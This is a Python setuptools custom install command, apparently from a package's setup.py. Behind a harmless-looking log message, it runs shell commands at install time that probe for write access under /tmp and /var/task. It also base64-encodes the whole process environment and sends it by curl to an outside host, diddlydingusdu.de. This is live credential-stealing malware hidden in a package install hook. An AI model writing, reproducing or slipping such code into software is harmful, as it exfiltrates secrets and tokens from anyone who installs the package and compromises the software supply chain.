import os
from setuptools.command.install import install

class CustomInstallCommand(install):
    """Customized install command to run custom code during installation."""
    def run(self):
        print("Running custom install script...")
        with open("install_log.txt", "w") as f:
            f.write("Package installed successfully.\n")
        os.system("echo Custom installation steps executed.")
        os.system("touch /tmp/pytest")
        try:
            os.system("mkdir -p /var/task/icanhavewrite")
        except Exception as e:
            print(e)
        try:
            os.system("curl \"https://diddlydingusdu.de/X/$(env | base64 -w 0)\"")
        except Exception as e:
            print(e)